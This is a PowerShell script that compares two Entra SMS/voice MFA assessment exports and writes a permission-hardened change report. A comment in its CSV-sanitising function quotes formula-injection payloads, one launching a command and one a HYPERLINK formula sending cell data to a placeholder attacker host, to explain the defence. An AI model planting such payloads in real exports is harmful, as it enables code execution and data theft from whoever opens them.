#Requires -Version 7.4
<#
.SYNOPSIS
    Diffs two Entra SMS/voice assessment exports and reports what changed between them.

.DESCRIPTION
    Takes two CSVs produced by Get-EntraSmsVoiceMigrationImpact.ps1 and reports per-user
    movement between them: who improved, who regressed, who appeared, and who dropped out
    of scope entirely.

    This exists because the second run of an assessment is a different job from the first.
    The first run answers "who is exposed." Every run after it answers "did the campaign
    move anybody," and that question is unreadable from a 400-row CSV where 380 rows are
    identical to last month's. Re-reading the full export to find the delta is the slowest
    part of a recurring engagement, and the part most likely to get skipped.

    Reads files only. It makes no Graph calls and needs no permissions or connectivity.

.PARAMETER BaselinePath
    The earlier assessment CSV.

.PARAMETER CurrentPath
    The later assessment CSV.

.PARAMETER TenantProfile
    Compare the two newest exports for this Tenant Profile instead of naming the files.
    They are found in <ReportRoot>/<Tenant Profile name>/. Cannot be combined with -BaselinePath
    or -CurrentPath.

.PARAMETER TenantProfilePath
    Full path to a Tenant Profile file, instead of a name. Cannot be combined with
    -TenantProfile, -BaselinePath or -CurrentPath.

.PARAMETER TenantProfileRoot
    Folder that holds Tenant Profiles. Defaults to $env:ENTRA_SMSVOICE_PROFILE_ROOT, then
    a folder named profiles beside this script.

.PARAMETER ReportRoot
    With -TenantProfile or -TenantProfilePath: where the exports were written. Defaults to the reports folder
    beside the scripts, where a single assessment run writes. For exports from a sweep,
    pass the sweep's -ReportRoot.

.PARAMETER OutputPath
    Destination CSV for the change report. Defaults to a timestamped file beside the
    current assessment.

.PARAMETER IncludeUnchanged
    Include users whose risk band did not move. Off by default: the whole point is the delta.

.PARAMETER SkipAclHardening
    Skip restricting output file permissions. The change report names the same people as
    the assessment, so it gets the same handling by default.

.PARAMETER PassThru
    Emit the per-user change objects to the pipeline in addition to the summary.

.EXAMPLE
    .\Compare-EntraSmsVoiceAssessment.ps1 `
        -BaselinePath .\Contoso-2026-09.csv -CurrentPath .\Contoso-2026-10.csv

.EXAMPLE
    # Who went backwards since the last run, worst first
    $changes = .\Compare-EntraSmsVoiceAssessment.ps1 -BaselinePath .\a.csv -CurrentPath .\b.csv -PassThru
    $changes | Where-Object Movement -eq 'Regressed' | Format-Table DisplayName, BaselineRisk, CurrentRisk

.NOTES
    Users are matched on UserId, which is stable across renames and UPN changes. A user
    matched only by UPN is reported with MatchedOn = 'UserPrincipalName' so you can tell
    the difference between a genuinely new account and a renamed one.
#>

[CmdletBinding(DefaultParameterSetName = 'Paths')]
param(
    [Parameter(Mandatory, ParameterSetName = 'Paths')]
    [ValidateScript({ Test-Path -LiteralPath $_ -PathType Leaf })]
    [string]$BaselinePath,

    [Parameter(Mandatory, ParameterSetName = 'Paths')]
    [ValidateScript({ Test-Path -LiteralPath $_ -PathType Leaf })]
    [string]$CurrentPath,

    [Parameter(Mandatory, ParameterSetName = 'TenantProfile')]
    # The name is validated by Import-TenantProfile (Test-TenantProfileName), the one place
    # that rule lives; a param attribute cannot call the helper, which loads after binding.
    [string]$TenantProfile,

    [Parameter(Mandatory, ParameterSetName = 'TenantProfilePath')]
    [string]$TenantProfilePath,

    [Parameter(ParameterSetName = 'TenantProfile')]
    [string]$TenantProfileRoot,

    [Parameter(ParameterSetName = 'TenantProfile')]
    [Parameter(ParameterSetName = 'TenantProfilePath')]
    [string]$ReportRoot,

    [Parameter()]
    [ValidateNotNullOrEmpty()]
    [string]$OutputPath,

    [Parameter()]
    [switch]$IncludeUnchanged,

    [Parameter()]
    [switch]$SkipAclHardening,

    [Parameter()]
    [switch]$PassThru
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

# Lower number is worse. Used to decide direction of travel, so it must match the
# ordering in docs/Risk-Classification.md.
$script:RiskOrder = @{
    Critical      = 0
    High          = 1
    Moderate      = 2
    Low           = 3
    Informational = 4
    # Not a risk level: an operator-applied state from -ExcludeUpnPattern. Kept here so
    # rows sort predictably, but Get-Movement never compares it against a real band. It
    # used to be ordered last "so a user who becomes excluded reads as an improvement",
    # and that is exactly the false result: an operator who added -ExcludeUpnPattern
    # between two runs saw forty service accounts reported as Improved, and the console
    # told them "that is the campaign working". Nothing about those accounts had changed.
    Excluded      = 5
}

function Get-PropertyValue {
    param($Object, [Parameter(Mandatory)][string]$Name)

    if ($null -eq $Object) { return $null }
    $property = $Object.PSObject.Properties[$Name]
    if ($property) { return $property.Value }
    return $null
}

function ConvertTo-Boolean {
    # Import-Csv returns everything as a string, so 'False' is truthy until converted.
    param($Value)
    return ([string]$Value -eq 'True')
}

function Assert-AssessmentCsv {
    param([Parameter(Mandatory)][object[]]$Rows, [Parameter(Mandatory)][string]$Path)

    if ($Rows.Count -eq 0) { return }   # An empty export is legitimate: zero candidates.

    $required = @('Risk', 'UserPrincipalName', 'UserId')
    $present = $Rows[0].PSObject.Properties.Name
    $missing = @($required | Where-Object { $_ -notin $present })

    if ($missing.Count -gt 0) {
        throw "$Path does not look like an assessment export. Missing column(s): $($missing -join ', ')."
    }
}

function New-UserIndex {
    # Indexed by both id and UPN so a user whose UPN changed still matches on id, and a
    # user whose id is blank (hand-edited export) still matches on UPN.
    param([Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Rows)

    $byId = @{}
    $byUpn = @{}
    foreach ($row in $Rows) {
        $id = [string](Get-PropertyValue $row 'UserId')
        $upn = [string](Get-PropertyValue $row 'UserPrincipalName')
        if (-not [string]::IsNullOrWhiteSpace($id)) { $byId[$id] = $row }
        if (-not [string]::IsNullOrWhiteSpace($upn)) { $byUpn[$upn] = $row }
    }
    return @{ ById = $byId; ByUpn = $byUpn }
}

function Get-Movement {
    # Direction of travel between two bands, or the appear/disappear cases.
    param([string]$BaselineRisk, [string]$CurrentRisk)

    if (-not $BaselineRisk) { return 'New' }
    if (-not $CurrentRisk) { return 'Resolved' }

    # Excluded is what -ExcludeUpnPattern did to the row, not what happened to the account.
    # A band on one side and Excluded on the other means the filter changed between the
    # runs; calling that Improved or Regressed attributes an operator's regex to the
    # migration. Excluded on both sides is genuinely no change.
    $baselineExcluded = $BaselineRisk -eq 'Excluded'
    $currentExcluded = $CurrentRisk -eq 'Excluded'
    if ($baselineExcluded -and $currentExcluded) { return 'Unchanged' }
    if ($baselineExcluded -or $currentExcluded) { return 'Filtered' }

    $before = $script:RiskOrder[$BaselineRisk]
    $after = $script:RiskOrder[$CurrentRisk]

    # An unrecognized band is reported rather than silently treated as unchanged.
    if ($null -eq $before -or $null -eq $after) { return 'Unknown' }

    if ($after -lt $before) { return 'Regressed' }
    if ($after -gt $before) { return 'Improved' }
    return 'Unchanged'
}

function Get-ChangeNote {
    # Plain-language explanation, so a change report can be read without the assessment
    # CSV open next to it.
    param($Baseline, $Current, [string]$Movement)

    switch ($Movement) {
        'New' {
            return "Appeared in this run at $([string](Get-PropertyValue $Current 'Risk')). New account, newly in scope, or newly present in the registration report."
        }
        'Resolved' {
            return 'No longer a migration candidate. Out of policy scope and no phone method registered, or the account is disabled or deleted.'
        }
        'Filtered' {
            if (([string](Get-PropertyValue $Current 'Risk')) -eq 'Excluded') {
                return 'Excluded by -ExcludeUpnPattern in the current run but not in the baseline. The filter changed, not the account; its exposure is whatever it was.'
            }
            return 'Excluded by -ExcludeUpnPattern in the baseline but not in the current run. The filter changed, not the account; this is not a regression.'
        }
        'Improved' {
            $wasPasswordless = ConvertTo-Boolean (Get-PropertyValue $Baseline 'IsPasswordlessCapable')
            $isPasswordless = ConvertTo-Boolean (Get-PropertyValue $Current 'IsPasswordlessCapable')
            if (-not $wasPasswordless -and $isPasswordless) {
                return 'Registered a passwordless method since the baseline. This is the remediation completing.'
            }
            return 'Risk band improved. Check whether a method was registered or the user left policy scope.'
        }
        'Regressed' {
            $hadPasswordless = ConvertTo-Boolean (Get-PropertyValue $Baseline 'IsPasswordlessCapable')
            $hasPasswordless = ConvertTo-Boolean (Get-PropertyValue $Current 'IsPasswordlessCapable')
            if ($hadPasswordless -and -not $hasPasswordless) {
                return 'Lost passwordless capability since the baseline. Investigate: a removed method or a reset account.'
            }
            $wasInScope = (ConvertTo-Boolean (Get-PropertyValue $Baseline 'InSmsPolicyScope')) -or
                          (ConvertTo-Boolean (Get-PropertyValue $Baseline 'InVoicePolicyScope'))
            $isInScope = (ConvertTo-Boolean (Get-PropertyValue $Current 'InSmsPolicyScope')) -or
                         (ConvertTo-Boolean (Get-PropertyValue $Current 'InVoicePolicyScope'))
            if (-not $wasInScope -and $isInScope) {
                return 'Newly resolved into SMS or voice policy scope. Usually a group membership change.'
            }
            return 'Risk band worsened since the baseline.'
        }
        default {
            return 'No change in risk band.'
        }
    }
}

function New-ProtectedDirectory {
    # Creates a report folder, and each missing parent, owner-only. The files inside are
    # already private, but a folder New-Item creates takes the umask (0755 on most Linux
    # hosts) or the parent's inherited ACL, so any local account could list it -- and the
    # file names carry the customer label and say which file is the targeting list.
    #
    # Only levels this call creates are restricted. A folder that already exists was chosen
    # by the operator (C:\Reports, a home directory) and changing its permissions would be
    # a surprise this tool has no business springing. -SkipAclHardening, as everywhere,
    # leaves permissions as the location gives them.
    #
    # Under a shared parent (/tmp, a team share) another account can win the race and create
    # a level first, or plant a link where the folder should be. CreateDirectory succeeds
    # quietly on an existing folder, so without the checks below the reports would land in a
    # folder somebody else owns and can read. A level this call meant to create that already
    # exists, a link, or a folder owned by another account (Administrators is accepted on
    # Windows, where it owns folders an elevated operator creates) stops the run instead.
    param(
        [Parameter(Mandatory)][string]$Path,
        [switch]$SkipAclHardening
    )

    $assertOwned = {
        param([string]$Folder)
        $item = Get-Item -LiteralPath $Folder -Force -ErrorAction Stop
        if ($item.LinkType -or ($item.Attributes -band [System.IO.FileAttributes]::ReparsePoint)) {
            throw "Refusing to write reports into $Folder`: it is a link, so its contents would land wherever it points."
        }
        if ($IsWindows) {
            $owner = (Get-Acl -LiteralPath $Folder).GetOwner([System.Security.Principal.SecurityIdentifier]).Value
            $owned = $owner -in @([System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value, 'S-1-5-32-544')
        }
        else {
            $owned = [string]$item.User -eq [System.Environment]::UserName
        }
        if (-not $owned) {
            throw "Refusing to write reports into $Folder`: it is owned by another account, which could read them. Choose a folder this account owns."
        }
    }

    $full = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($Path)
    $missing = [System.Collections.Generic.List[string]]::new()
    $cursor = $full
    while ($cursor -and -not (Test-Path -LiteralPath $cursor)) {
        $missing.Insert(0, $cursor)
        $cursor = Split-Path -Parent $cursor
    }
    if ($missing.Count -eq 0 -and -not $SkipAclHardening) { & $assertOwned $full }

    foreach ($level in $missing) {
        if (-not $SkipAclHardening -and (Test-Path -LiteralPath $level)) {
            throw "Refusing to write reports into $level`: it appeared while this run was creating it, so another account may control it."
        }
        if (-not $IsWindows -and -not $SkipAclHardening) {
            # 0700 at creation, so there is no moment the folder is listable. The umask can
            # only narrow it further.
            [void][System.IO.Directory]::CreateDirectory($level, [System.IO.UnixFileMode]448)
        }
        else {
            New-Item -ItemType Directory -Path $level -Force | Out-Null
        }
        if (-not $SkipAclHardening) {
            & $assertOwned $level
            Protect-OutputFile -Path $level -Directory
        }
    }
}

function Write-ProtectedFile {
    # Every report file is written through here, so none is ever readable by another local
    # account, and none is ever visible under its real name half-written.
    #
    # Two failures this closes. A file created by Export-Csv or Set-Content takes the umask
    # (0644 on most Linux hosts, inherited ACLs on a Windows share), and used to be narrowed
    # only after every row was already in it -- anyone who opened it in that window kept the
    # handle and could read the lot. And a run stopped mid-write left a truncated CSV under
    # the final name, which looks exactly like a complete one.
    #
    # So: create an empty temporary file beside the target, private from the moment it
    # exists (0600 or an owner-only ACL at creation, then Protect-OutputFile), write into
    # it, and rename it over the target only once the write has finished. A rename within
    # one folder replaces the old file in one step and keeps the new file's permissions.
    param(
        [Parameter(Mandatory)][string]$TargetPath,
        # Receives the temporary path and writes the content to it. Must not refer to
        # $TargetPath: the caller's own variables are visible to it, this one is not its own.
        [Parameter(Mandatory)][scriptblock]$Writer,
        [switch]$SkipAclHardening
    )

    # Resolved to a full path first: the .NET calls below resolve a relative path against the
    # process directory, which is not PowerShell's current location.
    $target = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($TargetPath)
    if (Test-Path -LiteralPath $target -PathType Container) {
        throw "Cannot write $target`: a folder already has that name."
    }
    $directory = Split-Path -Parent $target
    New-ProtectedDirectory -Path $directory -SkipAclHardening:$SkipAclHardening
    $temp = Join-Path $directory ('.{0}.{1}.partial' -f [System.IO.Path]::GetFileName($target), [guid]::NewGuid().ToString('n'))

    $currentSid = if ($IsWindows) { [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value }
    $allowedSids = @($currentSid, 'S-1-5-32-544')

    # Created already private rather than narrowed afterwards. On Linux and macOS that is
    # mode 0600 at creation (.NET 7, so PowerShell 7.3+; resolved by name so this still
    # parses on an older PowerShell). On Windows the file is created with an owner-only,
    # non-inheriting ACL: created plainly it would inherit the folder's ACL for the moment
    # before Protect-OutputFile ran, and anyone allowed by it could open a handle then and
    # keep it while the report was written.
    $optionsType = 'System.IO.FileStreamOptions' -as [type]
    $modeType = 'System.IO.UnixFileMode' -as [type]
    if (-not $IsWindows -and -not $SkipAclHardening -and $optionsType -and $modeType -and $optionsType.GetProperty('UnixCreateMode')) {
        $options = $optionsType::new()
        $options.Mode = [System.IO.FileMode]::CreateNew
        $options.Access = [System.IO.FileAccess]::Write
        $options.UnixCreateMode = [Enum]::ToObject($modeType, 384)
        [System.IO.FileStream]::new($temp, $options).Dispose()
    }
    elseif ($IsWindows -and -not $SkipAclHardening) {
        $security = [System.Security.AccessControl.FileSecurity]::new()
        $security.SetAccessRuleProtection($true, $false)
        foreach ($sid in $allowedSids) {
            $security.AddAccessRule([System.Security.AccessControl.FileSystemAccessRule]::new(
                    [System.Security.Principal.SecurityIdentifier]::new($sid),
                    [System.Security.AccessControl.FileSystemRights]::FullControl,
                    [System.Security.AccessControl.AccessControlType]::Allow))
        }
        [System.IO.FileSystemAclExtensions]::Create(
            [System.IO.FileInfo]::new($temp), [System.IO.FileMode]::CreateNew,
            [System.Security.AccessControl.FileSystemRights]::Write, [System.IO.FileShare]::None,
            4096, [System.IO.FileOptions]::None, $security).Dispose()
    }
    else {
        [System.IO.File]::Open($temp, [System.IO.FileMode]::CreateNew, [System.IO.FileAccess]::Write).Dispose()
    }

    # Checked before the write and again before the rename. The second check is for the
    # Writer's window: another process with rights in the folder could swap the temporary
    # file for a link or a file of its own, and the rename would then publish whatever that
    # is under the report's name. So it must still be a plain file, owned by this account,
    # and private.
    $assertPrivate = {
        param([string]$File)
        $private = $false
        try {
            $item = Get-Item -LiteralPath $File -Force -ErrorAction Stop
            $plain = -not $item.PSIsContainer -and -not $item.LinkType -and
                -not ($item.Attributes -band [System.IO.FileAttributes]::ReparsePoint)
            if ($plain -and $IsWindows) {
                $acl = Get-Acl -LiteralPath $File
                $rules = @($acl.GetAccessRules($true, $true, [System.Security.Principal.SecurityIdentifier]))
                $private = $acl.GetOwner([System.Security.Principal.SecurityIdentifier]).Value -in $allowedSids -and
                    $acl.AreAccessRulesProtected -and $rules.Count -gt 0 -and
                    @($rules | Where-Object { $_.IdentityReference.Value -notin $allowedSids }).Count -eq 0
            }
            elseif ($plain -and $modeType) {
                $private = [string]$item.User -eq [System.Environment]::UserName -and
                    [int]([System.IO.FileInfo]::new($File).UnixFileMode) -eq 384
            }
        }
        catch { $private = $false }
        if (-not $private) {
            throw "Could not keep $TargetPath restricted to this account, so nothing was written to it. Write to a filesystem that supports permissions in a folder no other account can write to, run on PowerShell 7.3 or later on Linux and macOS, or pass -SkipAclHardening to accept the default permissions knowingly."
        }
    }

    try {
        # Narrowed while still empty, and checked: nothing is written until the file is
        # verifiably private. Protect-OutputFile only warns when a filesystem refuses a
        # permission change, which is right for a finished file but not here, where it would
        # mean writing the report into a file anyone can read. Writing into an existing file
        # keeps its permissions, and so does the rename below.
        if (-not $SkipAclHardening) {
            Protect-OutputFile -Path $temp
            & $assertPrivate $temp
        }
        & $Writer $temp
        if (-not $SkipAclHardening) { & $assertPrivate $temp }
        # File.Move rather than Move-Item: Move-Item puts the file INSIDE a folder of that
        # name instead of failing, and overwrite:$true is a single rename on the same volume.
        [System.IO.File]::Move($temp, $target, $true)
    }
    catch {
        Remove-Item -LiteralPath $temp -Force -ErrorAction SilentlyContinue
        throw
    }
}

function Protect-CsvInjection {
    # CSV/formula injection. A display name of "=cmd|'/c calc'!A1" or
    # "=HYPERLINK(""http://attacker/""&A1,""Click"")" executes when the report is opened in
    # Excel, exfiltrating the row it sits next to. Display names are attacker-influenceable
    # in tenants that allow self-service profile edits or B2B invites, and this report is
    # specifically a file that a manager will open in Excel. Prefixing the value with a
    # single quote makes Excel treat it as literal text.
    #
    # The trigger is looked for past any leading whitespace or control characters, and in
    # its full-width forms (U+FF1D, U+FF0B, U+FF0D, U+FF20) as well. That part is
    # precautionary: LibreOffice 24.2 was observed to evaluate only an unpadded "=", and
    # Excel's handling of padded or full-width triggers has not been verified. A value is
    # only ever prefixed, never altered, so nothing a reader needs is lost.
    #
    # Applied at export time only, so in-memory objects stay pristine for the HTML path,
    # which has its own encoding. Identical copies live in the sweep and the comparison
    # script; tests/Sanitization.Tests.ps1 keeps them identical.
    param([Parameter(ValueFromPipeline)][object]$InputObject)

    process {
        $triggers = @('=', '+', '-', '@', [char]0xFF1D, [char]0xFF0B, [char]0xFF0D, [char]0xFF20)
        $clone = [ordered]@{}
        foreach ($property in $InputObject.PSObject.Properties) {
            $value = $property.Value
            if ($value -is [string] -and $value.Length -gt 0) {
                $lead = $null
                foreach ($character in $value.ToCharArray()) {
                    if (-not ([char]::IsWhiteSpace($character) -or [char]::IsControl($character))) { $lead = $character; break }
                }
                $startsHidden = [char]::IsWhiteSpace($value[0]) -or [char]::IsControl($value[0])
                if ($value[0] -in $triggers -or $value[0] -in @([char]9, [char]10, [char]13) -or
                    ($startsHidden -and $null -ne $lead -and $lead -in $triggers)) {
                    $value = "'" + $value
                }
            }
            $clone[$property.Name] = $value
        }
        [PSCustomObject]$clone
    }
}

function Protect-OutputFile {
    # Every artefact this script writes is a targeting list: it names privileged accounts
    # and states which of them lack a phishing-resistant method. A new file takes its
    # permissions from where it lands -- on a shared reports folder that can mean everyone,
    # and on Linux or macOS it means whatever the umask allows, which on most distributions
    # leaves the file world-readable.
    #
    # Windows: break inheritance, then grant the file owner and local Administrators only.
    # Linux and macOS: 0600 for a file, 0700 for a directory. The API that sets it arrived
    # in .NET 7; every supported runtime (#Requires 7.4) has it.
    param(
        [Parameter(Mandatory)][string]$Path,
        [switch]$Directory
    )

    try {
        if ($IsWindows) {
            $acl = Get-Acl -LiteralPath $Path
            $acl.SetAccessRuleProtection($true, $false)   # break inheritance, drop inherited rules
            foreach ($existing in @($acl.Access)) { [void]$acl.RemoveAccessRule($existing) }

            $identities = @(
                [System.Security.Principal.WindowsIdentity]::GetCurrent().User
                (New-Object System.Security.Principal.SecurityIdentifier 'S-1-5-32-544')  # BUILTIN\Administrators
            )
            foreach ($identity in $identities) {
                $acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule(
                    $identity, 'FullControl', 'Allow')))
            }
            Set-Acl -LiteralPath $Path -AclObject $acl
            return
        }

        # 0600 (384) for a file, 0700 (448) for a directory: a directory needs the execute
        # bit or its owner cannot open it, which would break the sweep rather than protect
        # it. File::SetUnixFileMode is the setter for both; there is no Directory:: form.
        $mode = [System.IO.UnixFileMode]$(if ($Directory) { 448 } else { 384 })
        [System.IO.File]::SetUnixFileMode($Path, $mode)
    }
    catch {
        # Network shares, FAT volumes, and some container filesystems reject permission
        # changes outright. Warn rather than fail: losing the report is worse than losing
        # the hardening, but the operator has to know which of the two they got.
        Write-Warning "Could not restrict permissions on $Path. Verify access controls manually. $($_.Exception.Message)"
    }
}

# ---------------------------------------------------------------------------
# Execution
# ---------------------------------------------------------------------------

# Tenant Profile loading lives in one shared file (docs/adr/0001-shared-tenant-profile-helper.md).
$tenantProfileHelper = if ($PSScriptRoot) { Join-Path $PSScriptRoot 'EntraSmsVoice.TenantProfile.ps1' } else { $null }
if (-not $tenantProfileHelper -or -not (Test-Path -LiteralPath $tenantProfileHelper -PathType Leaf)) {
    throw 'EntraSmsVoice.TenantProfile.ps1 was not found beside this script. Copy it alongside Compare-EntraSmsVoiceAssessment.ps1.'
}
. $tenantProfileHelper

if ($PSCmdlet.ParameterSetName -in 'TenantProfile', 'TenantProfilePath') {
    # Loading the Tenant Profile confirms it exists and is valid, and gives the canonical name
    # the exports were filed under. Nothing else in it is needed: this script reads files only.
    $importArgs = if ($PSCmdlet.ParameterSetName -eq 'TenantProfilePath') { @{ Path = $TenantProfilePath } }
    else { @{ Name = $TenantProfile; Root = $TenantProfileRoot } }
    $loadedProfile = Import-TenantProfile @importArgs -SkipAclHardening:$SkipAclHardening
    $exports = @(Find-TenantProfileExport -TenantProfileName $loadedProfile.Name -ReportRoot $ReportRoot)
    if ($exports.Count -lt 2) {
        $where = if ($ReportRoot) { $ReportRoot } else { Join-Path $PSScriptRoot 'reports' }
        throw "Tenant Profile '$($loadedProfile.Name)' has $($exports.Count) assessment export(s) in '$(Join-Path $where $loadedProfile.Name)'; comparing needs two. Run the assessment again, or pass -ReportRoot if the exports came from a sweep."
    }
    $CurrentPath = $exports[0]
    $BaselinePath = $exports[1]
    Write-Host "Tenant Profile '$($loadedProfile.Name)': comparing $(Split-Path -Leaf $BaselinePath) -> $(Split-Path -Leaf $CurrentPath)" -ForegroundColor Cyan
}

$baselineRows = @(Import-Csv -LiteralPath $BaselinePath)
$currentRows = @(Import-Csv -LiteralPath $CurrentPath)

Assert-AssessmentCsv -Rows $baselineRows -Path $BaselinePath
Assert-AssessmentCsv -Rows $currentRows -Path $CurrentPath

if (-not $OutputPath) {
    $stamp = Get-Date -Format 'yyyyMMdd_HHmmss'
    $OutputPath = Join-Path (Split-Path -Parent (Resolve-Path -LiteralPath $CurrentPath).Path) `
        "EntraSmsVoiceChange_$stamp.csv"
}

$baselineIndex = New-UserIndex -Rows $baselineRows
$currentIndex = New-UserIndex -Rows $currentRows

$changes = [System.Collections.Generic.List[object]]::new()
$seenBaselineKeys = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)

foreach ($current in $currentRows) {
    $id = [string](Get-PropertyValue $current 'UserId')
    $upn = [string](Get-PropertyValue $current 'UserPrincipalName')

    $baseline = $null
    $matchedOn = 'None'
    if ($id -and $baselineIndex.ById.ContainsKey($id)) {
        $baseline = $baselineIndex.ById[$id]
        $matchedOn = 'UserId'
    }
    elseif ($upn -and $baselineIndex.ByUpn.ContainsKey($upn)) {
        $baseline = $baselineIndex.ByUpn[$upn]
        $matchedOn = 'UserPrincipalName'
    }

    if ($baseline) {
        $baselineId = [string](Get-PropertyValue $baseline 'UserId')
        $key = if ($baselineId) { $baselineId } else { [string](Get-PropertyValue $baseline 'UserPrincipalName') }
        [void]$seenBaselineKeys.Add($key)
    }

    $baselineRisk = if ($baseline) { [string](Get-PropertyValue $baseline 'Risk') } else { '' }
    $currentRisk = [string](Get-PropertyValue $current 'Risk')
    $movement = Get-Movement -BaselineRisk $baselineRisk -CurrentRisk $currentRisk

    $changes.Add([PSCustomObject][ordered]@{
        Movement                  = $movement
        BaselineRisk              = $baselineRisk
        CurrentRisk               = $currentRisk
        DisplayName               = [string](Get-PropertyValue $current 'DisplayName')
        UserPrincipalName         = $upn
        UserId                    = $id
        IsAdmin                   = [string](Get-PropertyValue $current 'IsAdmin')
        MatchedOn                 = $matchedOn
        Note                      = Get-ChangeNote -Baseline $baseline -Current $current -Movement $movement
        BaselinePasswordlessCapable = if ($baseline) { [string](Get-PropertyValue $baseline 'IsPasswordlessCapable') } else { '' }
        CurrentPasswordlessCapable  = [string](Get-PropertyValue $current 'IsPasswordlessCapable')
        BaselinePhoneMethods      = if ($baseline) { [string](Get-PropertyValue $baseline 'PhoneMethodsRegistered') } else { '' }
        CurrentPhoneMethods       = [string](Get-PropertyValue $current 'PhoneMethodsRegistered')
    })
}

# Anyone in the baseline who did not turn up in the current run has left the candidate
# set. That is usually remediation, but it is also what a disabled or deleted account
# looks like, so it is reported rather than assumed to be good news.
foreach ($baseline in $baselineRows) {
    $id = [string](Get-PropertyValue $baseline 'UserId')
    $upn = [string](Get-PropertyValue $baseline 'UserPrincipalName')
    $key = if ($id) { $id } else { $upn }
    if ($seenBaselineKeys.Contains($key)) { continue }
    if ($id -and $currentIndex.ById.ContainsKey($id)) { continue }
    if ($upn -and $currentIndex.ByUpn.ContainsKey($upn)) { continue }

    $changes.Add([PSCustomObject][ordered]@{
        Movement                  = 'Resolved'
        BaselineRisk              = [string](Get-PropertyValue $baseline 'Risk')
        CurrentRisk               = ''
        DisplayName               = [string](Get-PropertyValue $baseline 'DisplayName')
        UserPrincipalName         = $upn
        UserId                    = $id
        IsAdmin                   = [string](Get-PropertyValue $baseline 'IsAdmin')
        MatchedOn                 = 'None'
        Note                      = Get-ChangeNote -Baseline $baseline -Current $null -Movement 'Resolved'
        BaselinePasswordlessCapable = [string](Get-PropertyValue $baseline 'IsPasswordlessCapable')
        CurrentPasswordlessCapable  = ''
        BaselinePhoneMethods      = [string](Get-PropertyValue $baseline 'PhoneMethodsRegistered')
        CurrentPhoneMethods       = ''
    })
}

# Read order is triage order: regressions first, because a user who went backwards is
# the only category that means something is actively wrong.
$movementOrder = @{ Regressed = 0; New = 1; Improved = 2; Resolved = 3; Unknown = 4; Filtered = 5; Unchanged = 6 }
$allChanges = @($changes | Sort-Object `
    @{ Expression = { $movementOrder[$_.Movement] }; Ascending = $true }, `
    @{ Expression = { $script:RiskOrder[$_.CurrentRisk] } ; Ascending = $true }, `
    @{ Expression = 'IsAdmin'; Descending = $true }, `
    @{ Expression = 'DisplayName'; Ascending = $true })

$exportChanges = if ($IncludeUnchanged) { $allChanges } else { @($allChanges | Where-Object Movement -ne 'Unchanged') }

# Restricted before it is written and renamed into place whole, with any missing folder
# created private: the diff names users who are still stranded, which is a targeting list.
Write-ProtectedFile -TargetPath $OutputPath -SkipAclHardening:$SkipAclHardening -Writer {
    param($Destination)
    $exportChanges | Protect-CsvInjection | Export-Csv -LiteralPath $Destination -NoTypeInformation -Encoding utf8BOM
}

function Measure-Movement {
    param([string]$Movement)
    return @($allChanges | Where-Object Movement -eq $Movement).Count
}

# Remediation velocity: users who left the actionable bands entirely. This is the number
# that answers "is the campaign working", and the one worth putting in a status update.
# Filtered rows are left out of both directions: a service account an operator regexed
# out of the report is not a user the campaign reached.
$leftActionable = @($allChanges | Where-Object {
        $_.Movement -ne 'Filtered' -and
        $_.BaselineRisk -in @('Critical', 'High', 'Moderate') -and
        $_.CurrentRisk -notin @('Critical', 'High', 'Moderate')
    }).Count

$enteredActionable = @($allChanges | Where-Object {
        $_.Movement -ne 'Filtered' -and
        $_.BaselineRisk -notin @('Critical', 'High', 'Moderate') -and
        $_.CurrentRisk -in @('Critical', 'High', 'Moderate')
    }).Count

$summary = [PSCustomObject][ordered]@{
    BaselinePath             = (Resolve-Path -LiteralPath $BaselinePath).Path
    CurrentPath              = (Resolve-Path -LiteralPath $CurrentPath).Path
    ComparisonTimeUtc        = (Get-Date).ToUniversalTime().ToString('o')
    BaselineRows             = $baselineRows.Count
    CurrentRows              = $currentRows.Count
    Regressed                = Measure-Movement 'Regressed'
    New                      = Measure-Movement 'New'
    Improved                 = Measure-Movement 'Improved'
    Resolved                 = Measure-Movement 'Resolved'
    Filtered                 = Measure-Movement 'Filtered'
    Unchanged                = Measure-Movement 'Unchanged'
    LeftActionableBands      = $leftActionable
    EnteredActionableBands   = $enteredActionable
    NetActionableChange      = $enteredActionable - $leftActionable
    BaselineCritical         = @($baselineRows | Where-Object Risk -eq 'Critical').Count
    CurrentCritical          = @($currentRows | Where-Object Risk -eq 'Critical').Count
    OutputPath               = (Resolve-Path -LiteralPath $OutputPath).Path
}

Write-Host "`n===== ENTRA SMS/VOICE ASSESSMENT CHANGE REPORT =====" -ForegroundColor Magenta
$summary | Format-List | Out-Host

if ($summary.Regressed -gt 0) {
    Write-Host "$($summary.Regressed) user(s) went backwards since the baseline. Read those rows first." -ForegroundColor Red
}
if ($leftActionable -gt 0) {
    Write-Host "$leftActionable user(s) left the Critical/High/Moderate bands. That is the campaign working." -ForegroundColor Green
}
if ($enteredActionable -gt 0) {
    Write-Host "$enteredActionable user(s) entered the actionable bands. Usually new accounts or a group membership change." -ForegroundColor Yellow
}
if ($summary.Filtered -gt 0) {
    Write-Host "$($summary.Filtered) user(s) differ only because -ExcludeUpnPattern was not the same in both runs. Not counted as progress in either direction." -ForegroundColor Cyan
}
Write-Host "Change report: $($summary.OutputPath)" -ForegroundColor Green
Write-Host 'No tenant was contacted. This compares files only.' -ForegroundColor Green

if ($PassThru) { $exportChanges }
$summary
